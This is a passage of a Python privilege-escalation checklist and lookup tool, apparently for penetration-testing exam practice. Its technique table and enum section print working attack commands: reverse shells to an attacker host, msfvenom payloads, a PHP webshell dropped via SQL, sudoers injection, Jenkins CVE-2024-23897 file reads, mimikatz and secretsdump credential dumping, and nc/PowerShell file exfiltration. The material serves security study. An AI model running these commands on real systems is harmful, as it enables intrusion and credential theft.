#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
privesc_brain.py — privilege-escalation decision layer (checklist + lookup).

  Author: @Alh1nai  (https://github.com/Alh1nai)

Modes (CLI or interactive menu):
  parse              scan the writeup corpus -> privesc_knowledge.json (technique -> sources)
  checklist [os]     step-through privesc techniques, mark worked / failed / skip -> privesc_ledger.json
  lookup <query>     show a technique (or every technique for an OS) with hint + how + hit-rate
  report             write privesc_brain_report.md (technique -> confirmed sources + your outcomes)
  scan [file]        paste/pass winPEAS/linPEAS output -> shortlist techniques whose markers it matches
  enum               print the target-side enum + exfil + scan loop (winPEAS/linPEAS)

Design notes:
  * The TECHNIQUES table below mirrors oscp_toolkit.py's PRIVESC_MAP (single human-authoritative
    set of privesc methods) but adds per-technique `kw` (keyword signatures) so the writeup corpus
    can be auto-tagged.  The two can drift; keep TECHNIQUES in sync when you add a privesc method.
  * PRINT-ONLY: every "how" command is printed, never executed (exam constraint).
  * "confirmed" in the knowledge file = "the technique's DISTINCTIVE keywords appear in this
    rooted-box writeup" — i.e. weak evidence it was used somewhere.  Keywords use word-boundary
    matching to avoid 'tar'->'start' / 'sam'->'sample' false hits.  "failed" only ever comes from
    YOUR runs (writeups never document a failed attempt), so the hit-rate learns from you.

Files (written next to this script):
  privesc_knowledge.json   auto-parsed technique -> [sources]
  privesc_ledger.json      your checklist outcomes
  privesc_brain_report.md  exported markdown
"""

import os
import re
import sys
import json
import time

HERE = os.path.dirname(os.path.abspath(__file__))
DEFAULT_WRITEUPS = os.path.join(HERE, "writeups")  # point this at YOUR own writeup corpus
KNOWLEDGE_FILE = os.path.join(HERE, "privesc_knowledge.json")
LEDGER_FILE = os.path.join(HERE, "privesc_ledger.json")
REPORT_FILE = os.path.join(HERE, "privesc_brain_report.md")


class C:
    RESET = "\033[0m"; BOLD = "\033[1m"; DIM = "\033[2m"
    RED = "\033[31m"; GREEN = "\033[32m"; YELLOW = "\033[33m"
    BLUE = "\033[34m"; MAGENTA = "\033[35m"; CYAN = "\033[36m"; WHITE = "\033[37m"
    BOLD_RED = "\033[1;31m"; BOLD_GREEN = "\033[1;32m"; BOLD_YELLOW = "\033[1;33m"
    BOLD_CYAN = "\033[1;36m"; BOLD_WHITE = "\033[1;37m"


# ---------------------------------------------------------------------------
# TECHNIQUE UNIVERSE  (os: linux|windows|ad)
#   hint = the enum output that makes you try it
#   how  = the concrete commands (printed only, never run)
#   kw   = DISTINCTIVE keyword signatures (lowercase).  Bare tokens are matched
#          with word boundaries; phrases / paths / flags are matched literally.
# ---------------------------------------------------------------------------
TECHNIQUES = [
    # ---------------- LINUX ----------------
    {"id": "kernel", "os": "linux", "title": "Kernel exploit (DirtyPipe / eBPF / nft / PwnKit)",
     "hint": "uname -r falls inside a known CVE range; linpeas 'Linux Exploit Suggester' flags a match.",
     "how": ["uname -r; cat /etc/os-release", "linpeas.sh -> Linux Exploit Suggester section",
             "confirm kernel version, compile PoC on-target, run -> root"],
     "kw": ["dirty pipe", "dirtypipe", "cve-2022-0847", "cve-2021-4034", "pwnkit", "cve-2022-32250", "ebpf", "nftables"]},
    {"id": "sudo_gtfo", "os": "linux", "title": "sudo -l -> sudo su - / GTFOBins",
     "hint": "sudo -l shows (ALL : ALL) ALL, a NOPASSWD entry, or one restricted binary.",
     "how": ["sudo -l", "full: sudo su - (or sudo -i)", "restricted binary -> GTFOBins one-liner"],
     "kw": ["gtfobins", "nopasswd", "sudo su", "sudo -l"]},
    {"id": "root_cron", "os": "linux", "title": "Writable root cron / script overwrite",
     "hint": "pspy64 (or linpeas cron) shows root re-running a script YOU can write, or a module it imports.",
     "how": ["pspy64 -pf -i 1000", "ls -al <path>  (owner == you => writable)",
             "echo '<revshell>' > <path> ; wait for cron"],
     "kw": ["cron", "pspy", "crontab"]},
    {"id": "tar_wildcard", "os": "linux", "title": "tar wildcard cron injection (--checkpoint)",
     "hint": "root cron runs `tar ... *` inside a dir you can write.",
     "how": ["echo '' > '--checkpoint=1'", "echo '' > '--checkpoint-action=exec=sh shell.sh'",
             "echo 'echo \"<u> ALL=(root) NOPASSWD: ALL\" > /etc/sudoers' > shell.sh"],
     "kw": ["--checkpoint", "checkpoint-action"]},
    {"id": "suid", "os": "linux", "title": "SUID binary -> GTFOBins / PATH hijack",
     "hint": "find / -perm -4000 -type f 2>/dev/null shows a non-standard setuid binary.",
     "how": ["find / -perm -4000 -type f 2>/dev/null -ls", "strings <suid> | grep -E 'cat|tar|cp|python'",
             "GTFOBins the binary, or PATH-hijack a command it calls"],
     "kw": ["suid", "setuid", "-perm -4000"]},
    {"id": "capabilities", "os": "linux", "title": "Linux capabilities (getcap) -> priv / file read",
     "hint": "getcap -r / 2>/dev/null shows an unusual cap (cap_setuid, cap_dac_read_search).",
     "how": ["getcap -r / 2>/dev/null", "cap_dac_read_search -> cat /root/root.txt",
             "cap_setuid+ep -> GTFOBins-style setuid shell"],
     "kw": ["getcap", "cap_setuid", "cap_dac_read_search"]},
    {"id": "zip_crack", "os": "linux", "title": "Backup zip -> zip2john -> crack -> creds",
     "hint": "a backup dir holds a password-protected .zip.",
     "how": ["zip2john file.zip > hash", "john --wordlist=rockyou.txt hash",
             "7z x file.zip -> grep -ri 'passw' -> su <user>"],
     "kw": ["zip2john"]},
    {"id": "git_creds", "os": "linux", "title": "Creds in .git history / config -> switch user",
     "hint": ".git/ exposed, or a config file (configuration.php, database.php, .env).",
     "how": ["git-dumper http://<ip>/.git ./dump  (or git log / git show)", "grep -ri 'passw' config/ *.env", "su <user> -> sudo -l"],
     "kw": [".git", "git-dumper", "git log", "git show"]},
    {"id": "ssh_key", "os": "linux", "title": "Leaked SSH key -> login as another user",
     "hint": "id_rsa / authorized_keys in a user dir, backup, or exposed share.",
     "how": ["find / -name 'id_rsa' -o -name '*.pem' 2>/dev/null", "chmod 600 key; ssh -i key <user>@<ip>"],
     "kw": ["id_rsa", "authorized_keys", "id_ed25519", ".pem"]},
    {"id": "jdwp", "os": "linux", "title": "JDWP debug port running as root -> RCE",
     "hint": "ps aux shows java -Xdebug -Xrunjdwp:...address=8000 as root.",
     "how": ["searchsploit jdwp -> 46501.py", "ssh -R 8000:localhost:8000 kali@<kali>",
             "python2 46501.py -t 127.0.0.1 -p 8000 --cmd 'nc <kali> <port> -e sh'"],
     "kw": ["jdwp", "xdebug"]},
    {"id": "snmp_creds", "os": "linux", "title": "SNMP nsExtendObjects -> leaked creds",
     "hint": "161/udp open; snmpwalk -c public nsExtendObjects reveals a reset script + output.",
     "how": ["snmpwalk -v2c -c public <ip> NET-SNMP-EXTEND-MIB::nsExtendObjects", "read args/output -> reuse creds"],
     "kw": ["nsextend", "snmpwalk"]},
    {"id": "jenkins_root", "os": "linux", "title": "Jenkins on localhost (8080) as root -> script console / CVE-2024-23897",
     "hint": "ss -tlnp shows 127.0.0.1:8080 running as root (java -jar .../jenkins.war), or anonymous FTP leaked a config.xml naming it.",
     "how": ["curl -s http://127.0.0.1:8080/api/json  (JSON without auth = anonymous read ON, even if / 403s)",
             "curl -s http://127.0.0.1:8080/login | grep -io 'unlock jenkins'  (setup wizard pending = initialAdminPassword never rotated)",
             "# CVE-2024-23897 (<=2.441): first line of any readable file leaks into an error:",
             "curl -s -o /tmp/jc.jar http://127.0.0.1:8080/jnlpJars/jenkins-cli.jar",
             "java -jar /tmp/jc.jar -s http://127.0.0.1:8080/ connect-node '@/root/.jenkins/secrets/initialAdminPassword'",
             "# ERROR: No such agent \"<FILE LINE 1>\" exists.  (connect-node/delete-node/delete-job/build leak; help/who-am-i/get-job do NOT)",
             "CRUMB=$(curl -s -c jk -b jk http://127.0.0.1:8080/crumbIssuer/api/json | python3 -c 'import sys,json;print(json.load(sys.stdin)[\"crumb\"])')",
             "curl -s -c jk -b jk -X POST http://127.0.0.1:8080/j_spring_security_check -H \"Jenkins-Crumb: $CRUMB\" --data-urlencode j_username=admin --data-urlencode j_password='<pw>' --data-urlencode from=/",
             "# 2.401.x posts to j_spring_security_check (j_acegi_security_check 404s)",
             "curl -s -b jk http://127.0.0.1:8080/whoAmI/api/json  (authorities:[\"authenticated\"] = in)",
             "curl -s -b jk -X POST http://127.0.0.1:8080/script -H \"Jenkins-Crumb: $CRUMB\" --data-urlencode \"script=println ['id'].execute().text\"",
             "# Script Console runs as the Jenkins service user - often root.  stash: cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash"],
     "kw": ["jenkins", "cve-2024-23897", "initialadminpassword", "script console", "jetty", "groovy"]},
    {"id": "xampp_pma", "os": "windows", "title": "XAMPP phpMyAdmin 403 (Require local) -> tunnel from 127.0.0.1 / hit MySQL direct",
     "hint": "Apache/2.4 (Win64) banner; 403 body says 'New XAMPP security concept ... only from the local network'. A valid PMA session still 403s — it is a SOURCE-IP check, not auth.",
     "how": ["# the cookie is the filename MINUS the sess_ prefix: file sess_klk75...01 => Cookie: PHPSESSID=klk75...01",
             "nmap -p3306 <ip> ; mysql -h <ip> -u root    # XAMPP root is usually passwordless - skip PMA entirely",
             "# LFI path: read the creds file:  C:\\xampp\\phpMyAdmin\\config.inc.php  /  C:\\xampp\\passwords.txt",
             "# bypass Require local by making the source 127.0.0.1 (needs exec on the box):",
             "chisel.exe client <kali>:8000 R:8081:127.0.0.1:80      # kali: ./chisel server -p 8000 --reverse",
             "plink.exe -R 8081:127.0.0.1:80 kali@<kali>",
             "curl -H 'Cookie: PHPSESSID=<id>' http://127.0.0.1:8081/phpmyadmin/",
             "# X-Forwarded-For does NOT work (stock XAMPP has no mod_remoteip)",
             "# once root@localhost:  SELECT LOAD_FILE('C:/xampp/htdocs/wp-config.php');",
             "#                      SELECT \"<?php system($_GET['c']); ?>\" INTO OUTFILE 'C:/xampp/htdocs/s.php';"],
     "kw": ["xampp", "phpmyadmin", "require local", "win64", "pma", "httpd-xampp"]},
    {"id": "cron_analysis", "os": "linux", "title": "Cron job analysis (cat the files, not just ls) -> writable job / wildcard",
     "hint": "cat (never only ls) /etc/crontab + /etc/cron.d/* + /etc/cron.daily|hourly|weekly/* + crontab -l; then pspy64 for the ones you can't read.",
     "how": ["cat /etc/crontab /etc/cron.d/*   (read the FILES — ls -lah /etc/cron* is just recon, it hides the job bodies)",
             "grep -v '^#' /etc/crontab  (the PATH= line: a writable dir first on PATH = plant a binary to hijack a later command)",
             "ls -la /etc/cron.*  + cat each job script  (owner == you => overwrite it with a revshell)",
             "pspy64 -pf -i 1000  (>3 min)  for root jobs in /var/spool/cron/crontabs you cannot read",
             "systemctl list-timers --all  (systemd timers — the cron you forgot about)",
             "wildcard jobs (tar/rsync/chown ... * in a writable dir) -> GTFOBins --checkpoint / -e sh trick"],
     "kw": ["cron", "crontab", "pspy", "cron.d", "systemd timer", "list-timers"]},
    # ---------------- WINDOWS ----------------
    {"id": "potato", "os": "windows", "title": "SeImpersonatePrivilege -> Potato family -> SYSTEM",
     "hint": "whoami /priv shows SeImpersonatePrivilege Enabled (typical for service/IIS/SQL accounts).",
     "how": ["whoami /priv | findstr SeImpersonate", "upload PrintSpoofer64.exe (or GodPotato/SigmaPotato) + nc64.exe",
             ".\\PrintSpoofer64.exe -c \"nc64.exe <kali> <port> -e powershell\""],
     "kw": ["seimpersonate", "printspoofer", "godpotato", "sigmapotato"]},
    {"id": "sebackup", "os": "windows", "title": "SeBackupPrivilege / Backup Operators -> ntds.dit",
     "hint": "whoami /priv shows SeBackupPrivilege + SeRestorePrivilege, or you're in Backup Operators.",
     "how": ["whoami /priv | findstr SeBackup", "diskshadow -> shadow copy -> copy ntds.dit + system",
             "impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL -> admin hash"],
     "kw": ["sebackup", "backup operators", "diskshadow", "ntds.dit", "wbadmin"]},
    {"id": "svc_binary", "os": "windows", "title": "Modifiable service binary / Server Operators -> replace -> SYSTEM",
     "hint": "PowerUp/WinPEAS 'Modifiable Service Files' flags a LocalSystem service, or you're in Server Operators.",
     "how": ["powerup Invoke-AllChecks -> ModifiableFile", "sc.exe config <svc> binPath= \"C:\\temp\\nc64.exe -e cmd <kali> <port>\"",
             "or msfvenom -f exe payload -> sc.exe stop <svc>; copy payload <path>; sc.exe start <svc>"],
     "kw": ["modifiable service", "binpath", "sc.exe", "server operators", "unquoted service"]},
    {"id": "dll_hijack", "os": "windows", "title": "DLL hijack / sideload (service or theme)",
     "hint": "a signed binary/service loads a DLL from a writable dir (Procmon NAME NOT FOUND on a .dll).",
     "how": ["procmon filter -> missing DLL in writable folder", "msfvenom -p windows/x64/shell_reverse_tcp ... -f dll -o <name>.dll",
             "drop DLL -> restart service / trigger load -> SYSTEM"],
     "kw": ["dll hijack", "sideload", "procmon", "_vrf", "tzres.dll"]},
    {"id": "sam_system", "os": "windows", "title": "SAM/SYSTEM dump -> secretsdump -> admin hash",
     "hint": "C:\\windows.old\\...SAM+SYSTEM present, or Backup Operators / reg save access.",
     "how": ["reg.exe save hklm\\sam sam; reg.exe save hklm\\system system",
             "impacket-secretsdump -sam sam -system system LOCAL", "evil-winrm -i <ip> -u administrator -H <hash>"],
     "kw": ["windows.old", "reg save"]},
    {"id": "mimikatz", "os": "windows", "title": "mimikatz sekurlsa::logonpasswords",
     "hint": "SYSTEM shell on a host with interactive/RDP logons (a DA has logged in).",
     "how": ["upload mimikatz.exe", "privilege::debug -> sekurlsa::logonpasswords", "PtH / evil-winrm -H <hash>"],
     "kw": ["mimikatz", "sekurlsa", "logonpasswords"]},
    {"id": "laps", "os": "windows", "title": "LAPS -> read local admin password",
     "hint": "domain runs LAPS (AdmPwd); you hold read rights on ms-Mcs-AdmPwd.",
     "how": ["Get-AdmPwdPassword -ComputerName <host>  (or ldapsearch ms-Mcs-AdmPwd)", "log in as local admin -> SYSTEM"],
     "kw": ["laps", "admpwd", "ms-mcs-admpwd"]},
    {"id": "putty", "os": "windows", "title": "PuTTY session registry -> plaintext creds -> RDP",
     "hint": "WinPEAS 'PuTTY Sessions' shows a stored -pw '<password>'.",
     "how": ["winpeas.exe -> 'Putty Sessions' / RegKey", "xfreerdp3 /u:<user> /p:<pass> /v:<ip>"],
     "kw": ["putty"]},
    {"id": "psreadline", "os": "windows", "title": "PowerShell history (PSReadLine) -> creds",
     "hint": "check the PSReadLine console history file.",
     "how": ["type C:\\Users\\<u>\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt", "grep for creds"],
     "kw": ["psreadline", "consolehost_history"]},
    {"id": "keepass", "os": "windows", "title": "KeePass / password-manager dump -> master pw -> PtH",
     "hint": ".kdbx / KeePass dump / LastPass store in a user or ProgramData dir.",
     "how": ["keepass2john db.kdbx > hash", "hashcat -m 13400 -> master password", "open DB -> NTLM hash / key -> PtH"],
     "kw": ["keepass", "kdbx", "lastpass"]},
    {"id": "gpo", "os": "windows", "title": "GPO abuse -> SharpGPOAbuse -> SYSTEM",
     "hint": "BloodHound shows you hold Write over a GPO / GPO Scheduled Tasks.",
     "how": ["SharpGPOAbuse.exe --AddComputerTask --Command \"cmd /c nc ...\"", "gpupdate /force -> task runs as SYSTEM"],
     "kw": ["sharpgpoabuse", "group policy"]},
    {"id": "semanage", "os": "windows", "title": "SeManageVolumePrivilege -> SeManageVolumeExploit -> DLL hijack",
     "hint": "whoami /priv shows SeManageVolumePrivilege (Disabled is fine) on the LATERAL account.",
     "how": [".\\SeManageVolumeExploit.exe  (grants you Full Control on C:\\)",
             "copy /Y tzres.dll C:\\Windows\\System32\\wbem\\tzres.dll", "systeminfo -> wmiprvse loads tzres.dll -> SYSTEM"],
     "kw": ["semanagevolume", "tzres.dll", "runascs"]},
    {"id": "bin_hash", "os": "windows", "title": "Interesting binary leaks a hash -> crack -> admin login",
     "hint": "an admintool.exe / custom binary errors with (or stores) a hash.",
     "how": ["run it / read panic message -> extract MD5/NTLM", "hashcat -m 1000 (or hashes.com)", "log in as admin"],
     "kw": ["admintool"]},
    {"id": "aie", "os": "windows", "title": "AlwaysInstallElevated MSI -> SYSTEM",
     "hint": "reg query AlwaysInstallElevated = 1 on BOTH HKLM and HKCU (HKCU alone does not work). PowerUp/WinPEAS flag both.",
     "how": ["reg query HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated",
             "reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated",
             "msfvenom -p windows/x64/shell_reverse_tcp LHOST=<kali> LPORT=443 -f msi -o evil.msi",
             "msiexec /quiet /qn /i evil.msi    # /quiet + /qn = fully silent, no user prompt",
             "⚠ listener must be up FIRST (FIFO-fed: mkfifo f; nohup bash -c 'tail -f f | ncat -lvnp 443 > s.log' &)"],
     "kw": ["alwaysinstallelevated", "msiexec", "msi", "installer"]},
    # ---------------- AD ----------------
    {"id": "kerberoast", "os": "ad", "title": "Kerberoast -> crack TGS -> service creds",
     "hint": "88 open + any domain cred; GetUserSPNs shows a service account.",
     "how": ["impacket-GetUserSPNs <dom>/<user>:<pass> -dc-ip <ip> -request", "hashcat -m 13100 -> crack TGS"],
     "kw": ["kerberoast", "targetedkerberoast", "getuserspns"]},
    {"id": "xp_cmdshell", "os": "ad", "title": "SQL xp_cmdshell -> RCE / SeImpersonate",
     "hint": "MSSQL creds (or windows-auth); the SQL service account can xp_cmdshell.",
     "how": ["impacket-mssqlclient <dom>/<svc>:<pw>@<ip> -windows-auth", "enable_xp_cmdshell; xp_cmdshell whoami",
             "if SeImpersonate -> PrintSpoofer via xp_cmdshell"],
     "kw": ["xp_cmdshell", "mssql"]},
    {"id": "bloodhound", "os": "ad", "title": "BloodHound ACL edges -> takeover",
     "hint": "SharpHound reveals GenericAll/GenericWrite/WriteDACL/ForceChangePassword or group membership.",
     "how": ["GenericAll on user -> net user <victim> 'NewPass!' /domain", "GenericWrite -> targetedKerberoast.py",
             "Backup Operators -> reg save -> secretsdump -> DA"],
     "kw": ["bloodhound", "genericall", "genericwrite", "writedacl", "forcechangepassword"]},
    {"id": "dcsync", "os": "ad", "title": "secretsdump / DCSync -> Domain Admin hash",
     "hint": "DA-able context: local admin on the DC, a DA account, or Backup Operators.",
     "how": ["impacket-secretsdump <dom>/<user>:<pass>@<dc_ip> -just-dc-ntlm", "evil-winrm -i <dc> -u administrator -H <hash>"],
     "kw": ["dcsync", "secretsdump", "ntds.dit"]},
    {"id": "adcs", "os": "ad", "title": "ADCS abuse -> certificate -> Domain Admin (ESC1/7/8/9/15/16)",
     "hint": "certipy find -vulnerable shows a weak CA/template.",
     "how": ["certipy find -u <u>@<dom> -p <p> -dc-ip <dc> -vulnerable", "ESC1 -> certipy req -template <vuln> -upn administrator",
             "certipy auth -pfx administrator.pfx -> NTLM -> DCSync"],
     "kw": ["certipy", "adcs", "esc1", "esc7", "esc8", "esc9", "esc15", "esc16"]},
    {"id": "rbcd", "os": "ad", "title": "Resource-Based Constrained Delegation -> impersonate admin",
     "hint": "BloodHound shows GenericAll/GenericWrite over a computer/DC.",
     "how": ["impacket-addcomputer -> set msDS-AllowedToActOnBehalfOfOtherIdentity", "impacket-getST -spn cifs/<target> -impersonate administrator", "use ticket -> admin"],
     "kw": ["rbcd", "constrained delegation", "msds-allowedtoactonbehalfof", "s4u2self"]},
    {"id": "hash_spray", "os": "ad", "title": "lsassy / hash spray across subnet",
     "hint": "pivoted internal; hold NTLM hashes from one box.",
     "how": ["nxc winrm <range> -u users.txt -H hashes.txt --continue-on-success", "evil-winrm -i <ip> -u <user> -H <hash>"],
     "kw": ["lsassy", "hash spray", "pass the hash"]},
    {"id": "gpp", "os": "ad", "title": "GPP password (cpassword) -> decrypt",
     "hint": "SYSVOL Groups.xml holds a cpassword attribute.",
     "how": ["findstr /S cpassword \\\\<dom>\\sysvol\\*.xml", "gpp-decrypt <cpassword>"],
     "kw": ["cpassword", "groups.xml"]},
]


# ---------------------------------------------------------------------------
# JSON persistence
# ---------------------------------------------------------------------------
def load_json(path, default):
    try:
        with open(path, "r") as f:
            return json.load(f)
    except (OSError, ValueError):
        return default


def save_json(path, data):
    with open(path, "w") as f:
        json.dump(data, f, indent=2, ensure_ascii=False)
    return path


def default_ledger():
    return {"updated": None,
            "techniques": {t["id"]: {"worked": 0, "failed": 0, "skipped": 0, "notes": []} for t in TECHNIQUES}}


# ---------------------------------------------------------------------------
# Writeup parsing
# ---------------------------------------------------------------------------
def _match(kw, text):
    """Bare token -> word-boundary regex; phrase/path/flag (space . - /) -> literal substring.
    Long tokens (>=7) allow a prefix match so 'seimpersonate' catches the concatenated
    'SeImpersonatePrivilege' in `whoami /priv` output; short tokens stay strict so 'esc1'
    can't match 'esc15' and 'laps' can't match 'overlaps'."""
    if any(ch in kw for ch in " .-/"):
        return kw in text
    if len(kw) >= 7:
        return re.search(r"\b" + re.escape(kw), text) is not None
    return re.search(r"\b" + re.escape(kw) + r"\b", text) is not None


def clean_source_name(path):
    """Turn a writeup path into a short source label."""
    name = os.path.basename(path)
    name = os.path.splitext(name)[0]
    name = name.replace("_ 0xdf hacks stuff", "").replace("HTB_ ", "").replace("HTB_", "")
    return name.strip() or name


def parse_writeups(writeup_dir):
    """Scan every .txt under writeup_dir and tag each technique whose keywords appear."""
    if not os.path.isdir(writeup_dir):
        print(f"{C.BOLD_RED}✗ writeup dir not found: {writeup_dir}{C.RESET}")
        return None

    files = []
    for root, _dirs, fns in os.walk(writeup_dir):
        for fn in sorted(fns):
            if fn.lower().endswith(".txt"):
                files.append(os.path.join(root, fn))

    if not files:
        print(f"{C.BOLD_RED}✗ no .txt writeups under {writeup_dir}{C.RESET}")
        return None

    knowledge = {"generated": time.time(), "sources": len(files),
                 "techniques": {t["id"]: [] for t in TECHNIQUES},
                 "source_names": []}

    for path in files:
        try:
            text = open(path, "r", errors="ignore").read().lower()
        except OSError:
            continue
        label = clean_source_name(path)
        knowledge["source_names"].append(label)
        for t in TECHNIQUES:
            if any(_match(kw, text) for kw in t["kw"]):
                knowledge["techniques"][t["id"]].append(label)

    save_json(KNOWLEDGE_FILE, knowledge)
    return knowledge


# ---------------------------------------------------------------------------
# Lookup helpers
# ---------------------------------------------------------------------------
def technique_by_id(tid):
    for t in TECHNIQUES:
        if t["id"] == tid:
            return t
    return None


def find_techniques(query):
    q = query.lower().strip()
    if q in ("linux", "windows", "ad"):
        return [t for t in TECHNIQUES if t["os"] == q]
    hits = []
    for t in TECHNIQUES:
        hay = " ".join([t["title"], t["id"], t["hint"], " ".join(t["kw"])]).lower()
        if q in hay or q in t["id"]:
            hits.append(t)
    return hits


def history_line(t, knowledge, ledger):
    confirmed = knowledge.get("techniques", {}).get(t["id"], []) if knowledge else []
    rec = (ledger.get("techniques", {}).get(t["id"], {}) if ledger else {})
    w, f, s = rec.get("worked", 0), rec.get("failed", 0), rec.get("skipped", 0)
    tries = w + f
    rate = f"{w}/{tries}" if tries else "—"
    conf = f"{len(confirmed)} source(s)" if confirmed else "no writeup evidence"
    return confirmed, w, f, s, rate, conf


def print_technique(t, knowledge=None, ledger=None, idx=None):
    confirmed, w, f, s, rate, conf = history_line(t, knowledge, ledger)
    head = f"{idx}. " if idx is not None else ""
    print(f"\n  {C.BOLD_WHITE}{head}{t['title']}{C.RESET}  {C.DIM}[{t['os']}]{C.RESET}")
    print(f"  {C.BOLD_YELLOW}🔎 hint:{C.RESET} {C.DIM}{t['hint']}{C.RESET}")
    for h in t["how"]:
        print(f"      {C.CYAN}$ {h}{C.RESET}")
    print(f"  {C.DIM}writeups: {conf}  ·  your runs: worked={w} failed={f} skipped={s}  ·  hit-rate {rate}{C.RESET}")


# ---------------------------------------------------------------------------
# Scan mode — cross-reference enum output (winPEAS/linPEAS/whoami) against techniques
# ---------------------------------------------------------------------------
def read_enum_text(args):
    """Return enum output text from a path argument, piped stdin, or an interactive prompt."""
    if args and os.path.isfile(args[0]):
        return open(args[0], "r", errors="ignore").read()
    if not sys.stdin.isatty():
        return sys.stdin.read()
    path = input(f"{C.BOLD_CYAN}  path to winPEAS/linPEAS/whoami output file: {C.RESET}").strip()
    if path and os.path.isfile(path):
        return open(path, "r", errors="ignore").read()
    print(f"{C.BOLD_RED}  ✗ no file or stdin input{C.RESET}")
    return None


def _scan_footer():
    print(f"\n  {C.DIM}re-run target enum:{C.RESET} {C.CYAN}.\\winPEASx64.exe | Out-File C:\\Users\\Public\\w.txt -Encoding utf8{C.RESET}"
          f" {C.DIM}→ exfil → {C.RESET}{C.CYAN}scan w.txt{C.RESET}  {C.DIM}(full cheat: {C.RESET}{C.CYAN}privesc_brain.py enum{C.RESET}{C.DIM}){C.RESET}")


def scan_enum(text):
    """Shortlist techniques whose distinctive markers appear in enum output."""
    t = text.lower()
    found = []
    for tech in TECHNIQUES:
        hits = [kw for kw in tech["kw"] if _match(kw, t)]
        if hits:
            found.append((tech, hits))
    if not found:
        print(f"{C.BOLD_YELLOW}  no technique markers matched — is this winPEAS/linPEAS/whoami output?{C.RESET}")
        _scan_footer()
        return
    found.sort(key=lambda x: -len(x[1]))
    print(f"\n{C.BOLD_CYAN}{'='*64}{C.RESET}")
    print(f"{C.BOLD_CYAN}  ENUM SCAN — techniques your output points to (most markers first){C.RESET}")
    print(f"{C.BOLD_CYAN}{'='*64}{C.RESET}")
    for tech, hits in found:
        print(f"\n  {C.BOLD_WHITE}{tech['title']}{C.RESET}  {C.DIM}[{tech['os']}]  {C.BOLD_YELLOW}({len(hits)} marker{'s' if len(hits) > 1 else ''}){C.RESET}")
        print(f"  {C.BOLD_YELLOW}🔎 hint:{C.RESET} {C.DIM}{tech['hint']}{C.RESET}")
        for h in tech["how"]:
            print(f"      {C.CYAN}$ {h}{C.RESET}")
        print(f"  {C.DIM}matched: {', '.join(hits)}{C.RESET}")
    _scan_footer()


def print_target_enum():
    """Print the target-side enum + exfil + scan loop (Windows and Linux)."""
    print(f"\n{C.BOLD_CYAN}{'='*64}{C.RESET}")
    print(f"{C.BOLD_CYAN}  TARGET-SIDE ENUM → EXFIL → SCAN{C.RESET}")
    print(f"{C.BOLD_CYAN}{'='*64}{C.RESET}")
    print(f"\n  {C.BOLD_WHITE}WINDOWS — run on the box{C.RESET}")
    print(f"      {C.CYAN}.\\winPEASx64.exe | Out-File -FilePath C:\\Users\\Public\\winLoot.txt -Encoding utf8{C.RESET}")
    print(f"  {C.BOLD_WHITE}Kali listener first:{C.RESET}")
    print(f"      {C.CYAN}nc -lvnp <port> > winpeas_out.txt{C.RESET}")
    print(f"  {C.BOLD_WHITE}exfil (native PowerShell, no certutil):{C.RESET}")
    print(f"      {C.CYAN}$s=New-Object System.Net.Sockets.TcpClient('<kali>',<port>);$f=[System.IO.File]::ReadAllBytes('C:\\Users\\Public\\winLoot.txt');$s.GetStream().Write($f,0,$f.Length);$s.Close(){C.RESET}")
    print(f"  {C.BOLD_WHITE}then scan here:{C.RESET}")
    print(f"      {C.CYAN}python3 privesc_brain.py scan winpeas_out.txt{C.RESET}")
    print(f"\n  {C.BOLD_WHITE}LINUX — run on the box{C.RESET}")
    print(f"      {C.CYAN}./linpeas.sh | tee /tmp/linLoot.txt{C.RESET}")
    print(f"  {C.BOLD_WHITE}exfil back (kali listener first: {C.CYAN}nc -lvnp <port> > linLoot.txt{C.RESET}{C.BOLD_WHITE}):{C.RESET}")
    print(f"      {C.CYAN}nc <kali> <port> < /tmp/linLoot.txt{C.RESET}")
    print(f"  {C.BOLD_WHITE}then scan here:{C.RESET}")
    print(f"      {C.CYAN}python3 privesc_brain.py scan linLoot.txt{C.RESET}")


# ---------------------------------------------------------------------------
# Checklist mode
# ---------------------------------------------------------------------------
def run_checklist(os_filter, knowledge, ledger):
    techs = [t for t in TECHNIQUES if t["os"] == os_filter] if os_filter in ("linux", "windows", "ad") else TECHNIQUES
    # sort: techniques with writeup evidence first, then by your prior success
    techs.sort(key=lambda t: (
        -(len(knowledge["techniques"].get(t["id"], [])) if knowledge else 0),
        -(ledger["techniques"].get(t["id"], {}).get("worked", 0)),
    ))

    print(f"\n{C.BOLD_CYAN}{'='*64}{C.RESET}")
    print(f"{C.BOLD_CYAN}  PRIVESC CHECKLIST — {os_filter or 'ALL'}   ([w]orked [f]ailed [s]kip [q]uit){C.RESET}")
    print(f"{C.BOLD_CYAN}{'='*64}{C.RESET}")
    for t in techs:
        print_technique(t, knowledge, ledger)
        ans = input(f"  {C.BOLD_GREEN}→ {C.RESET}").strip().lower()
        if ans == "q":
            break
        rec = ledger["techniques"][t["id"]]
        if ans == "w":
            rec["worked"] += 1
            note = input(f"    {C.DIM}one-line note (what made it click): {C.RESET}").strip()
            if note:
                rec["notes"].append(note)
        elif ans == "f":
            rec["failed"] += 1
            note = input(f"    {C.DIM}why did it fail? (saves the gotcha): {C.RESET}").strip()
            if note:
                rec["notes"].append(note)
        elif ans == "s":
            rec["skipped"] += 1
        else:
            print(f"    {C.DIM}unrecognised — skipping (w/f/s/q){C.RESET}")
    ledger["updated"] = time.time()
    save_json(LEDGER_FILE, ledger)
    print(f"\n{C.BOLD_GREEN}✔ ledger saved -> {LEDGER_FILE}{C.RESET}")


# ---------------------------------------------------------------------------
# Report
# ---------------------------------------------------------------------------
def gen_report(knowledge, ledger):
    lines = ["# Privilege Escalation — Hit-Rate Report\n",
             f"_generated {time.strftime('%Y-%m-%d %H:%M')} · "
             f"writeup sources parsed: {knowledge.get('sources', 0) if knowledge else 0} · "
             f"your checklist runs included_\n"]
    lines.append("| OS | Technique | Writeup evidence | Your runs (w/f) | Hit-rate |")
    lines.append("|---|---|---|---|---|")
    for osname in ("linux", "windows", "ad"):
        for t in [x for x in TECHNIQUES if x["os"] == osname]:
            confirmed, w, f, s, rate, conf = history_line(t, knowledge, ledger)
            ev = str(len(confirmed)) if confirmed else "—"
